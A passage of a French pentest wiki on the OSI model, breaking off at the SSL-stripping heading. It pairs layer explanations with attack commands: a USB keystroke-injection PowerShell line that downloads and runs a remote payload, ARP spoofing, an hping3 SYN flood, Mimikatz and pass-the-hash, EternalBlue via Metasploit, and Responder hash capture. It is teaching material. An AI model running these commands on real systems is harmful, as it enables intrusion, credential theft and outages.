# Modèle OSI — Wiki complet pour le pentest

> Référence technique et vulgarisée des 7 couches OSI, avec protocoles, mécanismes internes, et vecteurs d'attaque associés.  
> Pensé pour la pratique : chaque couche est cadrée par son impact offensif réel.

---

## Table des matières

1. [Pourquoi le modèle OSI ?](#1-pourquoi-le-modèle-osi-)
2. [Vue d'ensemble des 7 couches](#2-vue-densemble-des-7-couches)
3. [Couche 1 — Physique](#3-couche-1--physique-physical)
4. [Couche 2 — Liaison de données](#4-couche-2--liaison-de-données-data-link)
5. [Couche 3 — Réseau](#5-couche-3--réseau-network)
6. [Couche 4 — Transport](#6-couche-4--transport)
7. [Couche 5 — Session](#7-couche-5--session)
8. [Couche 6 — Présentation](#8-couche-6--présentation-presentation)
9. [Couche 7 — Application](#9-couche-7--application)
10. [Le voyage d'un paquet HTTP — les 7 couches en action](#10-le-voyage-dun-paquet-http--les-7-couches-en-action)
11. [Mapping couches / outils pentest](#11-mapping-couches--outils-pentest)
12. [Mémo rapide](#12-mémo-rapide)

---

## 1. Pourquoi le modèle OSI ?

Le modèle OSI (Open Systems Interconnection) a été créé en 1984 par l'ISO pour standardiser la façon dont les systèmes informatiques communiquent entre eux. Avant lui, chaque constructeur faisait sa propre sauce — un ordinateur IBM ne pouvait pas parler à un DEC sans middleware propriétaire.

L'idée centrale est simple : **découper la communication réseau en 7 couches indépendantes**, chacune ayant un rôle précis et ne connaissant que ses voisines directes. Comme une chaîne de montage : chaque poste fait son boulot, passe le résultat au suivant, sans se soucier de ce qui se passe deux postes plus loin.

**Pourquoi c'est fondamental en cybersécurité :**

Chaque attaque réseau ou applicative cible une couche précise. Si tu ne sais pas à quelle couche opère un outil ou une technique, tu travailles à l'aveugle. Quand tu lances `nmap`, tu travailles en couche 3 et 4. Quand tu utilises Burp Suite, tu travailles en couche 7. Quand tu fais de l'ARP spoofing, tu travailles en couche 2. La couche détermine l'outil, le vecteur d'attaque, et la surface exposée.

**Modèle OSI vs modèle TCP/IP :**

En pratique sur internet, c'est le modèle TCP/IP (4 couches) qui est utilisé, pas l'OSI (7 couches). Mais l'OSI reste la référence pédagogique universelle parce qu'il est plus granulaire. Le mapping est simple :

| Modèle OSI | Modèle TCP/IP |
|---|---|
| Couche 7 Application | Couche Application |
| Couche 6 Présentation | Couche Application |
| Couche 5 Session | Couche Application |
| Couche 4 Transport | Couche Transport |
| Couche 3 Réseau | Couche Internet |
| Couche 2 Liaison | Couche Accès réseau |
| Couche 1 Physique | Couche Accès réseau |

---

## 2. Vue d'ensemble des 7 couches

```
┌─────────────────────────────────────────────────────────────┐
│  #  │  Nom          │  Unité      │  Protocoles clés        │
├─────────────────────────────────────────────────────────────┤
│  7  │  Application  │  Données    │  HTTP, DNS, FTP, SMTP   │
│  6  │  Présentation │  Données    │  TLS/SSL, JPEG, JSON    │
│  5  │  Session      │  Données    │  SMB, NetBIOS, RPC      │
├─────────────────────────────────────────────────────────────┤
│  4  │  Transport    │  Segment    │  TCP, UDP, QUIC         │
├─────────────────────────────────────────────────────────────┤
│  3  │  Réseau       │  Paquet     │  IP, ICMP, ARP, BGP     │
│  2  │  Liaison      │  Trame      │  Ethernet, Wi-Fi, ARP   │
│  1  │  Physique     │  Bit        │  RJ45, fibre, Wi-Fi RF  │
└─────────────────────────────────────────────────────────────┘
```

**La règle de lecture :**

* Les couches **hautes (5-6-7)** concernent les applications et les logiciels. C'est là que vit Burp Suite.
* La couche **4 (Transport)** est la frontière — elle garantit que les données arrivent bien.
* Les couches **basses (1-2-3)** concernent le réseau physique et logique. C'est là que vivent nmap, Wireshark, et les attaques réseau.

**Le principe d'encapsulation :**

Quand tu envoies une requête HTTP, chaque couche **enveloppe** la donnée dans son propre format avant de la passer à la couche du dessous :

```
[Données HTTP]
→ Couche 6 chiffre avec TLS         → [TLS record [données HTTP]]
→ Couche 4 découpe en segments TCP  → [TCP header [TLS record [données]]]
→ Couche 3 ajoute l'IP              → [IP header [TCP [TLS [données]]]]
→ Couche 2 ajoute Ethernet          → [Eth header [IP [TCP [TLS [données]]]] FCS]
→ Couche 1 transforme en signal     → 101010110001...
```

À la réception, chaque couche **désencapsule** — elle lit son header, enlève l'enveloppe, et passe le contenu à la couche du dessus.

---

## 3. Couche 1 — Physique (Physical)

### Rôle

La couche la plus basse de toutes. Elle ne s'occupe que d'une chose : **transporter des bits d'un point A à un point B sous forme de signal physique**. Pas de logique, pas d'adressage, pas de protocole à proprement parler. Juste des 0 et des 1 encodés sous forme de tension électrique, d'impulsion lumineuse, ou d'onde radio.

C'est la couche du câble, de la prise RJ45, de l'antenne Wi-Fi, de la fibre optique.

### Comment ça fonctionne

Un bit `1` peut être représenté par une tension de +2,5V, et un bit `0` par -2,5V (encodage NRZ). Sur une fibre optique, ce sera une impulsion laser vs l'absence d'impulsion. Sur Wi-Fi, une variation de phase ou d'amplitude d'une onde radio.

Le débit dépend du medium :

| Support | Débit typique | Distance max |
|---|---|---|
| Ethernet RJ45 Cat 5e | 1 Gbps | 100 m |
| Ethernet Cat 6a | 10 Gbps | 100 m |
| Fibre monomode | 100 Gbps+ | 80 km+ |
| Wi-Fi 6 (802.11ax) | ~9,6 Gbps théoriques | ~50 m indoor |

La couche 1 ne sait pas si les bits qu'elle transporte sont un email, une vidéo YouTube, ou une attaque SQL. Elle s'en fiche. Elle transporte, point.

### Ce que cette couche ne fait PAS

Elle ne corrige pas les erreurs, ne réorganise pas les bits, ne sait pas d'où vient la donnée ni où elle doit aller. Tout ça, c'est le boulot des couches supérieures.

### Attaques et vecteurs offensifs

**Physical tap (écoute physique)**  
Brancher un dispositif sur un câble réseau pour capturer tout le trafic qui passe. Simple sur un réseau non chiffré — tu récupères tout en clair.

**Rogue hardware — USB Rubber Ducky**  
Un Rubber Ducky est une clé USB qui se fait passer pour un clavier HID (Human Interface Device) auprès du système. Quand quelqu'un la branche, l'OS voit un "clavier légitime" qui tape automatiquement des commandes à 1000 frappes/seconde. C'est une attaque couche 1 parce que l'OS fait confiance au signal physique USB avant même que le système d'exploitation ait chargé ses défenses logicielles.

```
Attaque type "drop USB" :
1. Tu programmes une clé Rubber Ducky avec un reverse shell PowerShell
2. Tu la laisses sur le parking de la cible (social engineering)
3. Un employé curieux la branche
4. Le "clavier" tape automatiquement : powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://ton-serveur/payload.ps1')"
5. Tu as un shell sur le réseau interne
```

**Wi-Fi Evil Twin**  
Créer un point d'accès Wi-Fi avec le même SSID qu'un réseau légitime. Les appareils se connectent automatiquement — tout leur trafic passe par toi. C'est du Man-in-the-Middle initié à la couche physique radio.

**Wiretapping / écoute hertzienne**  
Avec une antenne directionnelle et un SDR (Software Defined Radio comme HackRF), tu peux intercepter des communications radio non chiffrées à distance. Utilisé contre des téléphones DECT, des badges RFID, ou des communications industrielles légacy.

**Flipper Zero**  
Outil multi-protocoles qui opère sur les fréquences radio (433 MHz, 868 MHz, NFC, RFID). Peut lire des badges de contrôle d'accès, rejouer des codes de télécommandes, ou analyser des signaux radio.

### Outils pentest

| Outil | Usage |
|---|---|
| HackRF One | SDR — émission/réception radio jusqu'à 6 GHz |
| Flipper Zero | Multi-protocoles radio (NFC, RFID, sub-GHz) |
| USB Rubber Ducky | Injection de frappes clavier via USB |
| OMG Cable | Câble Lightning/USB avec puce d'attaque intégrée |
| Wireshark (mode promiscuous) | Capture de tout le trafic sur le réseau local |

---

## 4. Couche 2 — Liaison de données (Data Link)

### Rôle

La couche 2 gère la **communication directe entre deux machines sur le même réseau physique** (même segment réseau, même LAN). Elle introduit les **adresses MAC** (Media Access Control) — des identifiants physiques uniques gravés dans chaque carte réseau.

Là où la couche 1 ne voit que des bits, la couche 2 les organise en **trames** (frames) avec un header contenant les adresses MAC source et destination.

**La distinction couche 2 vs couche 3 :**

* Couche 2 = communication sur le LAN (réseau local, même switch)
* Couche 3 = communication entre réseaux différents (internet, routage IP)

Si tu envoies un paquet à une machine sur le même réseau Wi-Fi que toi, la couche 2 suffit. Si tu accèdes à un serveur distant, la couche 3 prend le relais.

### Adresses MAC

Une adresse MAC ressemble à `aa:bb:cc:dd:ee:ff` — 6 octets en hexadécimal. Les 3 premiers octets identifient le fabricant (OUI — Organizationally Unique Identifier). Les 3 derniers sont un identifiant unique attribué par le fabricant.

```
aa:bb:cc = Fabricant (ex: 00:1A:2B = Cisco)
dd:ee:ff = Numéro unique de la carte
```

Contrairement aux IP, les MAC ne se routent pas sur internet. Elles restent sur le segment local.

### Le protocole ARP — le talon d'Achille de la couche 2

ARP (Address Resolution Protocol) fait le lien entre l'IP (couche 3) et le MAC (couche 2). Quand ta machine veut envoyer un paquet à `192.168.1.1`, elle ne connaît que l'IP — elle a besoin du MAC pour construire la trame Ethernet. ARP envoie donc un **broadcast** (message à tout le monde) :

```
ARP Request (envoyé à FF:FF:FF:FF:FF:FF = tout le monde) :
"Qui a l'adresse IP 192.168.1.1 ? Dites-le à aa:bb:cc:dd:ee:ff"

ARP Reply (envoyé en unicast par la machine concernée) :
"192.168.1.1 c'est moi, mon MAC est 11:22:33:44:55:66"
```

Le résultat est stocké dans le **cache ARP** de ta machine pour éviter de re-demander à chaque fois.

**Le problème : ARP n'a aucune authentification.** N'importe qui peut envoyer une ARP Reply sans avoir été sollicité. C'est le fondement de l'ARP spoofing.

### Ethernet et les trames

Une trame Ethernet ressemble à :

```
┌──────────────────────────────────────────────────────────────┐
│ Dest MAC (6B) │ Src MAC (6B) │ Type (2B) │ Données │ FCS    │
│ ff:ff:ff:... │ aa:bb:cc:... │ 0x0800    │ payload │ 4B CRC │
└──────────────────────────────────────────────────────────────┘
```

* `Type 0x0800` = IPv4 dedans
* `Type 0x0806` = ARP dedans
* `FCS` = Frame Check Sequence, un CRC pour détecter les erreurs de transmission

### Attaques et vecteurs offensifs

**ARP Spoofing / ARP Poisoning**  
C'est l'attaque couche 2 la plus classique. Tu envoies des ARP Replies forgées pour empoisonner le cache ARP des victimes.

```
Scénario :
Réseau : Victime (192.168.1.10), Routeur/Gateway (192.168.1.1), Attaquant (192.168.1.50)

Attaquant envoie à la victime :
ARP Reply : "192.168.1.1 a le MAC aa:aa:aa:aa:aa:aa (ton propre MAC)"

Attaquant envoie au routeur :
ARP Reply : "192.168.1.10 a le MAC aa:aa:aa:aa:aa:aa (ton propre MAC)"

Résultat :
Victime → [pense envoyer au routeur] → envoie en fait à l'attaquant
Routeur → [pense répondre à la victime] → envoie en fait à l'attaquant
→ Man-in-the-Middle : tout le trafic passe par toi
```

```bash
# Avec arpspoof (dsniff)
echo 1 > /proc/sys/net/ipv4/ip_forward  # activer le forwarding pour ne pas couper le trafic
arpspoof -i eth0 -t 192.168.1.10 192.168.1.1   # empoisonner la victime
arpspoof -i eth0 -t 192.168.1.1 192.168.1.10   # empoisonner le routeur
```

**MAC Flooding**  
Inonder un switch avec des milliers de trames ayant des MAC sources forgées différentes. La table CAM du switch (qui associe MAC → port) sature et déborde → le switch se met à broadcaster tout le trafic sur tous les ports, comme un hub. Tu peux alors sniffer tout ce qui passe.

**VLAN Hopping**  
Les VLANs sont censés isoler des segments réseau virtuels sur un même switch physique. Avec une technique appelée "double tagging", tu peux forger une trame avec deux tags 802.1Q pour traverser un VLAN sur lequel tu n'es pas censé avoir accès.

**Rogue Access Point**  
Créer un point d'accès Wi-Fi frauduleux qui imite un réseau légitime. Les clients s'y connectent automatiquement (surtout si tu jams le vrai AP), et tout leur trafic passe par toi.

### Outils pentest

| Outil | Usage |
|---|---|
| arpspoof | ARP spoofing (paquet dsniff) |
| Bettercap | Framework MitM complet (ARP, DNS, HTTP) |
| ettercap | ARP poisoning + sniffing interactif |
| macchanger | Changer son adresse MAC |
| Wireshark | Analyser les trames Ethernet et ARP |
| aircrack-ng | Suite Wi-Fi (capture, crack WPA2, deauth) |

---

## 5. Couche 3 — Réseau (Network)

### Rôle

La couche 3 introduit le concept de **routage** — la capacité d'envoyer des données entre des réseaux différents, pas seulement sur le LAN local. Elle utilise des **adresses IP** (logiques, contrairement aux MAC qui sont physiques) et découpe les données en **paquets**.

Si la couche 2 dit "je livre ce colis à mon voisin direct", la couche 3 dit "je livre ce colis à quelqu'un de l'autre côté du monde, en passant par plusieurs intermédiaires (routeurs)".

### Le protocole IP

Une adresse IPv4 est sur 32 bits, notée en 4 octets décimaux : `192.168.1.42`.

```
En binaire : 11000000.10101000.00000001.00101010
              192      .168      .1        .42
```

L'adresse IP se compose de deux parties :
* La **partie réseau** (identifie le réseau)
* La **partie hôte** (identifie la machine sur ce réseau)

Le **masque de sous-réseau** dit comment diviser les 32 bits. `/24` (ou `255.255.255.0`) = les 24 premiers bits sont le réseau, les 8 derniers sont l'hôte → 254 adresses utilisables.

**Entête IP — ce que tu vois dans Wireshark :**

```
┌─────────────────────────────────────────────────────────────────┐
│ Ver(4b) │ IHL(4b) │ TOS(8b)  │ Total Length (16b)             │
│ Identification (16b)         │ Flags(3b) │ Fragment Offset(13b)│
│ TTL (8b) │ Protocol (8b)     │ Header Checksum (16b)           │
│ Source IP (32b)                                                  │
│ Destination IP (32b)                                             │
│ Options (variable)                                               │
└─────────────────────────────────────────────────────────────────┘
```

Champs critiques pour le pentest :

**TTL (Time To Live)**  
Compteur décrémenté à chaque routeur traversé. Quand il atteint 0, le paquet est détruit et un message ICMP "Time Exceeded" est renvoyé à l'expéditeur. Empêche les paquets de boucler indéfiniment.

Les valeurs initiales par défaut varient selon l'OS :

| OS | TTL initial |
|---|---|
| Linux / Unix | 64 |
| Windows | 128 |
| Cisco IOS | 255 |
| macOS | 64 |

En pentest, si tu reçois un paquet avec TTL=119, tu sais que la cible est probablement Windows (128 - 9 sauts = 119). C'est du **fingerprinting OS passif**.

**Protocol**  
Indique ce qui est encapsulé dans le paquet IP : `6` = TCP, `17` = UDP, `1` = ICMP.

### ICMP — Le protocole de diagnostic

ICMP (Internet Control Message Protocol) opère en couche 3. C'est lui derrière `ping` et `traceroute`.

```bash
# ping = envoi d'ICMP Echo Request, attente d'ICMP Echo Reply
ping 8.8.8.8
→ ICMP type 8 (Echo Request) → 8.8.8.8
← ICMP type 0 (Echo Reply)   ← 8.8.8.8

# traceroute = envoie des paquets avec TTL croissant (1, 2, 3...)
# Chaque routeur qui décrémente TTL à 0 renvoie un ICMP "Time Exceeded"
# → on cartographie le chemin
traceroute target.com
1  192.168.1.1   0.5ms   (ta box)
2  10.0.0.1      8ms     (FAI niveau 1)
3  72.14.196.1   12ms    (Google backbone)
...
```

### Le routage

Un routeur est une machine qui opère en couche 3 et maintient une **table de routage** — une liste qui associe des préfixes réseau à des interfaces de sortie :

```
Destination      Masque           Passerelle      Interface
0.0.0.0          0.0.0.0          10.0.0.1        eth0       ← route par défaut
192.168.1.0      255.255.255.0    0.0.0.0         eth1       ← réseau local direct
10.10.0.0        255.255.0.0      10.0.0.2        eth0       ← réseau distant
```

### Attaques et vecteurs offensifs

**IP Spoofing**  
Forger le champ "Source IP" d'un paquet IP pour se faire passer pour une autre machine. Utilisé massivement dans les attaques DDoS par amplification (tu envoies une requête en usurpant l'IP de la victime → le serveur répond à la victime avec un paquet 100x plus grand).

```
Amplification DNS :
1. Attaquant forge une requête DNS avec Source IP = victime
2. Envoie cette requête à des serveurs DNS ouverts
3. Les serveurs répondent à la victime avec de gros paquets
4. Facteur d'amplification : jusqu'à 70x le volume envoyé
```

**Scanning de ports et découverte réseau**  
nmap opère principalement en couche 3 et 4. En couche 3, il utilise ICMP et des paquets IP forgés pour cartographier le réseau.

```bash
# Découverte de machines actives (ICMP ping sweep)
nmap -sn 192.168.1.0/24

# Scan TCP SYN (couche 4 mais initié depuis couche 3)
nmap -sS -p 1-65535 192.168.1.1

# OS fingerprinting via TTL et options IP
nmap -O 192.168.1.1

# Traceroute + scan
nmap --traceroute 192.168.1.1
```

**ICMP Smurf Attack (DDoS)**  
Envoyer un ping broadcast en usurpant l'IP de la victime. Toutes les machines du réseau répondent à la victime. Obsolète sur les réseaux modernes, mais concept toujours pertinent.

**TTL Manipulation**  
En forgeant des paquets avec des TTL calculés, tu peux faire en sorte qu'un paquet soit vu par un IDS (qui reçoit la première version) mais rejeté par la cible (qui reçoit une version différente avec TTL expiré). Technique d'évasion IDS avancée.

**BGP Hijacking**  
BGP (Border Gateway Protocol) est le protocole qui gère le routage entre les grands opérateurs internet. Une mauvaise annonce de route BGP peut rediriger le trafic mondial vers toi. Des incidents réels ont dérouté le trafic AWS, Google, et même des banques centrales. Hors scope pentest standard, mais critique en sécurité des infrastructures.

### Outils pentest

| Outil | Usage |
|---|---|
| nmap | Scanner de ports, OS fingerprinting, découverte réseau |
| Wireshark | Analyse de paquets IP/ICMP en temps réel |
| Scapy | Forge de paquets IP/TCP/UDP/ICMP en Python |
| hping3 | Forge et envoi de paquets réseau (scan, flood, spoof) |
| masscan | Scanner de ports très rapide (millions/sec) |
| traceroute / tracert | Cartographie du chemin réseau |

---

## 6. Couche 4 — Transport

### Rôle

La couche 4 est la **frontière entre le réseau et les applications**. Son rôle : garantir (ou non) que les données arrivent complètes, dans l'ordre, et sans erreur. Elle introduit la notion de **ports** — des numéros qui permettent à une même machine d'avoir plusieurs communications simultanées.

Deux protocoles dominent :
* **TCP** (Transmission Control Protocol) : fiable, ordonné, contrôle d'erreur
* **UDP** (User Datagram Protocol) : rapide, pas de garantie, pas de connexion

### TCP — le protocole fiable

TCP est **orienté connexion** : avant d'échanger des données, les deux parties doivent établir une connexion via le **handshake en 3 étapes** (Three-Way Handshake).

```
Client                    Serveur
  │                          │
  │──── SYN ────────────────►│   "Je veux me connecter, mon numéro de séquence initial est X"
  │                          │
  │◄─── SYN-ACK ─────────────│   "OK, mon numéro est Y, j'accuse réception de X+1"
  │                          │
  │──── ACK ────────────────►│   "Reçu Y+1, connexion établie"
  │                          │
  │══════ DONNÉES ══════════►│   HTTP, TLS, etc.
  │                          │
  │──── FIN ────────────────►│   "Je veux fermer"
  │◄─── FIN-ACK ─────────────│
  │──── ACK ────────────────►│   Connexion fermée
```

**Les numéros de séquence** permettent de réordonner les segments si ils arrivent dans le désordre, et de détecter les pertes pour les retransmettre.

**Flags TCP :**

| Flag | Rôle |
|---|---|
| `SYN` | Synchronise — initie une connexion |
| `ACK` | Acquittement — confirme la réception |
| `FIN` | Fermeture propre |
| `RST` | Réinitialisation brutale (connexion coupée) |
| `PSH` | Push — envoie immédiatement sans bufferiser |
| `URG` | Urgent — données prioritaires |

**Entête TCP :**

```
┌────────────────────────────────────────────────────────┐
│ Port source (16b)      │ Port destination (16b)        │
│ Numéro de séquence (32b)                               │
│ Numéro d'acquittement (32b)                            │
│ Data offset │ Réservé │ Flags │ Window size (16b)      │
│ Checksum (16b)         │ Urgent pointer (16b)          │
└────────────────────────────────────────────────────────┘
```

### UDP — le protocole rapide

UDP ne fait pas de handshake, ne vérifie pas si les paquets sont arrivés, ne les réordonne pas. Il envoie et c'est tout. En contrepartie, il est beaucoup plus rapide et a un overhead minimal.

Usages typiques d'UDP :
* DNS (requêtes courtes, une réponse suffit)
* VoIP et streaming vidéo (mieux vaut perdre une frame que de figer)
* jeux en ligne (latence prioritaire sur la fiabilité)
* QUIC (le protocole de HTTP/3, UDP + fiabilité implémentée en couche applicative)

### Les ports

Les ports vont de 0 à 65535 :

| Plage | Nom | Exemples |
|---|---|---|
| 0-1023 | Ports bien connus (root requis) | 80 HTTP, 443 HTTPS, 22 SSH, 25 SMTP, 53 DNS |
| 1024-49151 | Ports enregistrés | 8080 HTTP alt, 3306 MySQL, 5432 PostgreSQL |
| 49152-65535 | Ports éphémères (dynamiques) | Ports source choisis par l'OS pour chaque connexion |

```
Quand ton navigateur se connecte à https://google.com:443 :
- Port destination : 443 (HTTPS, côté serveur)
- Port source : 54832 (éphémère, choisi par ton OS, côté client)

→ La paire (IP source, port source, IP dest, port dest) identifie une connexion TCP unique
→ C'est ce qui permet à ton OS d'avoir 200 onglets ouverts simultanément
```

### Attaques et vecteurs offensifs

**SYN Flood (DDoS)**  
Envoyer des milliers de SYN sans jamais envoyer le ACK final. Le serveur alloue des ressources pour chaque "demi-connexion" en attente. Sa table de connexions sature → il ne peut plus accepter de vraies connexions.

```bash
# hping3 SYN flood
hping3 -S --flood -V -p 80 192.168.1.1
# -S = flag SYN seulement
# --flood = envoie le plus vite possible
```

**Port Scanning — toutes les techniques nmap**

```bash
# TCP Connect Scan (classique, laisse des traces dans les logs)
nmap -sT target.com

# SYN Scan (stealth — n'envoie jamais le ACK final, moins de logs)
nmap -sS target.com

# UDP Scan (plus lent — pas de handshake pour confirmer l'ouverture)
nmap -sU target.com

# Scan furtif avec paquets forgés (FIN, NULL, XMAS)
nmap -sF target.com   # FIN scan
nmap -sN target.com   # NULL scan (aucun flag)
nmap -sX target.com   # XMAS scan (FIN+PSH+URG)

# Détection de version des services
nmap -sV -p 22,80,443 target.com

# Script NSE (Nmap Scripting Engine) — vulnérabilités connues
nmap --script vuln target.com
nmap --script http-sql-injection target.com
```

**TCP Session Hijacking**  
Si tu interceptes un échange TCP (via ARP spoofing par exemple), et que tu connais les numéros de séquence en cours, tu peux injecter des paquets TCP dans la session existante en te faisant passer pour l'une des parties.

**UDP Amplification (DDoS)**  
Protocoles UDP comme DNS, NTP, SSDP répondent avec des paquets beaucoup plus grands que les requêtes. En spoofant l'IP de la victime, tu génères un flux amplifié vers elle.

| Protocole | Facteur d'amplification |
|---|---|
| DNS | jusqu'à 70x |
| NTP | jusqu'à 556x |
| Memcached | jusqu'à 51200x |

**QUIC Bypass**  
HTTP/3 utilise QUIC (UDP port 443). Certains pare-feux filtrant uniquement TCP/443 laissent passer QUIC. Technique d'évasion de plus en plus documentée.

### Outils pentest

| Outil | Usage |
|---|---|
| nmap | Scanning TCP/UDP, détection de services |
| netcat (nc) | Connexions TCP/UDP manuelles, reverse shells |
| hping3 | Forge de paquets TCP/UDP, flood |
| masscan | Scan de ports ultra-rapide |
| Wireshark | Analyse des segments TCP/UDP |
| Metasploit | Exploitation via connexions TCP |

---

## 7. Couche 5 — Session

### Rôle

La couche 5 gère le **cycle de vie des sessions** — l'ouverture, le maintien, et la fermeture d'un dialogue entre deux applications. Si la couche 4 (TCP) garantit la livraison des paquets, la couche 5 gère la "conversation" dans son ensemble : qui parle quand, comment reprendre si la connexion est interrompue, comment synchroniser les échanges.

En pratique, la frontière entre couche 5 et couche 6-7 est floue dans les implémentations réelles. Mais certains protocoles vivent clairement ici.

### Protocoles clés

**SMB (Server Message Block)**  
Protocole de partage de fichiers et d'imprimantes sur les réseaux Windows. Il tourne sur le port TCP 445 et opère en couche 5. SMB gère l'authentification (NTLM ou Kerberos), l'établissement de sessions, et le contrôle d'accès aux ressources partagées.

```
Flux d'une session SMB :
1. TCP Connect (port 445) → couche 4
2. SMB NEGOTIATE → les deux parties s'accordent sur la version SMB
3. SMB SESSION_SETUP → authentification (NTLM ou Kerberos)
4. SMB TREE_CONNECT → connexion à un partage spécifique (\\serveur\partage)
5. Opérations : CREATE, READ, WRITE, CLOSE (sur les fichiers)
6. SMB LOGOFF → fermeture de session
```

**NetBIOS**  
Protocole legacy Windows pour la résolution de noms sur le LAN (avant que DNS devienne universel). Encore présent dans beaucoup d'environnements d'entreprise — c'est un vecteur d'attaque actif.

**RPC (Remote Procedure Call)**  
Permet à un programme d'exécuter une fonction sur une autre machine comme si elle était locale. Windows l'utilise massivement pour les services d'administration à distance.

**SQL Sessions**  
La connexion à une base de données (MySQL sur port 3306, PostgreSQL sur 5432, MSSQL sur 1433) implique une session couche 5 avec authentification, contexte de transaction, et isolation.

### Mécanismes de session

Une session en couche 5 a trois phases :

```
Établissement :
→ Négociation des paramètres (version, algorithmes, langues)
→ Authentification
→ Attribution d'un identifiant de session

Transfert de données :
→ La session est maintenue active
→ Heartbeats pour vérifier que l'interlocuteur est toujours là
→ Synchronisation si reconnexion nécessaire

Fermeture :
→ Libération propre des ressources côté serveur
→ Invalidation de l'identifiant de session
```

### Attaques et vecteurs offensifs

**Pass-the-Hash (PtH)**  
En Windows, l'authentification NTLM ne nécessite pas le mot de passe en clair — elle nécessite le **hash NTLM** du mot de passe. Si tu voles ce hash (via Mimikatz sur une machine compromise), tu peux l'utiliser directement pour t'authentifier sur SMB sans jamais casser le mot de passe.

```
Scénario Pass-the-Hash :
1. Tu compromets une machine via une autre faille
2. Tu extrais les hashes NTLM avec Mimikatz :
   sekurlsa::logonpasswords
   → [NTLM] : a87f3a337d73085c45f9416be5787d86
3. Tu utilises ce hash pour te connecter à d'autres machines :
   impacket-psexec administrateur@192.168.1.10 -hashes :a87f3a337d73085c45f9416be5787d86
4. Tu as un shell sur la machine cible sans connaître le mot de passe
```

**EternalBlue (MS17-010) — SMB**  
La vulnérabilité la plus célèbre de l'histoire récente. Un bug dans l'implémentation SMBv1 de Windows permettait une exécution de code à distance sans authentification. Exploitée par WannaCry en 2017 pour infecter des centaines de milliers de machines en quelques heures.

```bash
# Dans Metasploit
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.1.10
set LHOST 192.168.1.50
run
# → shell SYSTEM sur la cible si patchée
```

**Session Fixation**  
Une application web génère un ID de session avant l'authentification et le conserve après. L'attaquant impose un ID de session connu à la victime (via un lien forgé), attend qu'elle se connecte, et utilise ensuite ce même ID pour accéder à sa session authentifiée.

**Credential Capture avec Responder**  
Responder écoute les broadcasts NetBIOS et LLMNR sur le LAN. Quand une machine cherche un partage réseau inexistant (ex: `\\serveur-inexistant\share`), Responder répond "c'est moi" et capte le hash NTLM envoyé lors de la tentative d'authentification.

```bash
# Lancer Responder en écoute
python3 Responder.py -I eth0 -wrf

# Une machine sur le réseau tente d'accéder à \\inexistant\share
# → Responder capture le hash NTLM :
[SMB] NTLMv2-SSP Hash : WORKGROUP\utilisateur::MACHINE:aabbcc...:ddeeff...

# On crack le hash hors-ligne avec hashcat
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
```

**SMB Relay**  
Au lieu de cracker le hash, tu le relaies immédiatement vers une autre machine pour t'authentifier en temps réel.

### Outils pentest

| Outil | Usage |
|---|---|
| Responder | Capture de hashes NTLM via NBT-NS/LLMNR poisoning |
| Impacket | Suite Python pour attaques SMB/LDAP/Kerberos (psexec, secretsdump) |
| CrackMapExec (CME) | Swiss army knife du pentest Active Directory |
| Metasploit | Exploitation SMB, RPC |
| Mimikatz | Extraction de credentials Windows en mémoire |
| hashcat | Cracking de hashes NTLM, NTLMv2 |

---

## 8. Couche 6 — Présentation (Presentation)

### Rôle

La couche 6 est le **traducteur et le protecteur des données**. Son rôle : s'assurer que les données envoyées par une application sont compréhensibles par l'application réceptrice, quelle que soit la différence de systèmes ou d'architectures. Elle gère trois fonctions :

* **L'encodage / décodage** : convertir les données dans un format universel (UTF-8, ASCII, Base64)
* **La compression** : réduire la taille des données (gzip, deflate)
* **Le chiffrement** : protéger les données en transit (TLS/SSL)

### TLS/SSL — le chiffrement de la couche 6

TLS (Transport Layer Security), ancien SSL, c'est ce qui transforme HTTP en HTTPS. Il opère entre la couche 4 (TCP) et la couche 7 (HTTP) — c'est pour ça qu'il est classé en couche 6.

**Le handshake TLS 1.3 (version moderne et simplifiée) :**

```
Client                                          Serveur
  │                                                │
  │──── ClientHello ──────────────────────────────►│
  │     (versions TLS supportées, suites chiffrées,│
  │      clé publique Diffie-Hellman, nonce)        │
  │                                                │
  │◄─── ServerHello + Certificate + Finished ──────│
  │     (suite retenue, certificat X.509,           │
  │      clé publique DH du serveur, MAC de fin)    │
  │                                                │
  │──── Finished ──────────────────────────────────►│
  │     (confirmation, MAC de fin)                 │
  │                                                │
  │══════════ Données HTTP chiffrées ══════════════►│
```

Avec TLS 1.3, le handshake ne prend qu'un seul aller-retour (1-RTT) au lieu de deux pour TLS 1.2. Pour les connexions répétées, TLS 1.3 permet même 0-RTT (pas d'aller-retour du tout).

**Les composants de TLS :**

* **Certificat X.509** : identifie le serveur, signé par une Autorité de Certification (CA) de confiance. Contient la clé publique du serveur.
* **Diffie-Hellman (ECDHE)** : échange de clés sans jamais transmettre la clé secrète. Les deux parties génèrent un secret partagé à partir de leurs clés publiques.
* **AEAD** (Authenticated Encryption with Associated Data) : chiffrement + intégrité en un seul algorithme. AES-GCM ou ChaCha20-Poly1305.

**Les suites cryptographiques (cipher suites) :**

Une suite chiffrée définit l'ensemble des algorithmes utilisés :

```
TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384
      ↑         ↑         ↑        ↑
  Échange    Signature  Chiffr.   HMAC
  de clés              symétrique
```

**Suites à éviter (obsolètes / vulnérables) :**

| Suite | Problème |
|---|---|
| `*_RC4_*` | RC4 cassé, biais statistiques connus |
| `*_NULL_*` | Pas de chiffrement |
| `*_EXPORT_*` | Clés 40-56 bits (légalement affaibli en export US des années 90) |
| `*_DES_*` ou `*_3DES_*` | DES cassé, 3DES SWEET32 |
| `TLS_RSA_*` (sans ECDHE) | Pas de Perfect Forward Secrecy |

### Encodage Base64

Base64 est mentionné ici parce que c'est un encodage couche 6 omniprésent en sécurité. Il encode des données binaires en ASCII imprimable en utilisant un alphabet de 64 caractères (A-Z, a-z, 0-9, +, /).

**Important : Base64 n'est PAS du chiffrement.** C'est de l'encodage — n'importe qui peut décoder en quelques secondes.

```bash
# Encoder
echo -n "admin:password" | base64
→ YWRtaW46cGFzc3dvcmQ=

# Décoder
echo "YWRtaW46cGFzc3dvcmQ=" | base64 -d
→ admin:password

# En Python
import base64
base64.b64decode("YWRtaW46cGFzc3dvcmQ=")
→ b'admin:password'
```

En pentest tu rencontres Base64 partout : dans les JWT (les tokens sont en Base64url), dans les headers HTTP `Authorization: Basic`, dans les payloads SAML, dans les cookies d'applications.

### Attaques et vecteurs offensifs

**SSL Stripping**  
